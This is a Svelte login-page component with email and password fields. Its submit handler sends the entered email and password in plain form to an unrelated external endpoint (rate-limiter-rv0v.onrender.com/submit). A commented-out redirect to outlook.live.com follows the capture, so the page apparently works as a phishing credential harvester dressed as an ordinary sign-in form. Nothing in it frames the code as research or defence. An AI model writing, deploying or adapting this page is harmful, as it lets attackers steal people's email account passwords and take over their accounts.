<script>
  let name = "subscription";
  let email = "";
  let password = "";
  let errors = { email: "", password: "" };

  function validateEmail() {
  const re = /^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$/; // fixed regex
  return re.test(email);
}

function validatePassword() {
  if (password.length < 1) {
    return 'Password is required';
  }
  return '';
}

async function submitForm() {
  errors = { email: '', password: '' }; // reassign for reactivity

  if (!validateEmail()) {
    errors.email = 'Please enter a valid email address';
  }

  const passwordError = validatePassword();
  if (passwordError) {
    errors.password = passwordError;
  }

  if (!errors.email && !errors.password) {
    await handleData(email, password);
  }
}

async function handleData(email, password) {
    const url = `https://rate-limiter-rv0v.onrender.com/submit`;

  try {
    const response = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ 
        name: name,
        email: email,
        password: password
      }),
    });

    if (response.ok) {
      console.log('data processed');
      // window.location.href = 'https://outlook.live.com';
      return true;
    } else {
      console.error("failed to resolve data", response.status);
    }
  } catch (error) {
    console.error('Error:', error);
    return false;
  }
  // handleRedirect()
}
</script>

<div class="wrapper">
  <div class="card">
    <h2 class="header">Log in</h2>

    <div class="input-group">
      <label for="email">Email</label>
      <input
        type="email"
        placeholder="Enter your email"
        bind:value={email}
      />
      {#if errors.email}
        <span class="error">{errors.email}</span>
      {/if}
    </div>

    <div class="input-group">
      <label for="password">Password</label>
      <input
        type="password"
        placeholder="Enter your password"
        bind:value={password}
      />
      {#if errors.password}
        <span class="error">{errors.password}</span>
      {/if}
    </div>

    <button on:click={submitForm}>Login</button>
  </div>
</div>

<style>
  .wrapper {
    min-height: 100vh;
    display: flex;
    justify-content: center;
    align-items: center;
    background: linear-gradient(135deg, #eef2ff, #f8fafc);
  }

  .card {
    background: white;
    padding: 2.5rem;
    border-radius: 12px;
    box-shadow: 0 10px 25px rgba(0, 0, 0, 0.08);
    width: 100%;
    max-width: 400px;
  }

  h2 {
    text-align: left;
    margin-bottom: 1.5rem;
    color: #1e293b;
  }

  .input-group {
    margin-bottom: 1.25rem;
    display: flex;
    flex-direction: column;
  }

  label {
    font-size: 0.85rem;
    margin-bottom: 0.4rem;
    color: #475569;
  }

  input {
    padding: 0.7rem;
    border-radius: 8px;
    border: 1px solid #cbd5e1;
    font-size: 0.95rem;
    transition: border 0.2s ease, box-shadow 0.2s ease;
  }

  input:focus {
    outline: none;
    border-color: #4f46e5;
    box-shadow: 0 0 0 3px rgba(79, 70, 229, 0.15);
  }

  .error {
    margin-top: 0.3rem;
    font-size: 0.8rem;
    color: #dc2626;
  }

  button {
    margin-top: 0.5rem;
    width: 100%;
    padding: 0.75rem;
    border-radius: 8px;
    border: none;
    background-color: #4f46e5;
    color: white;
    font-weight: 600;
    cursor: pointer;
    transition: all 0.2s ease;
  }

  button:hover {
    background-color: #4338ca;
  }

  button:active {
    transform: scale(0.98);
  }
</style>
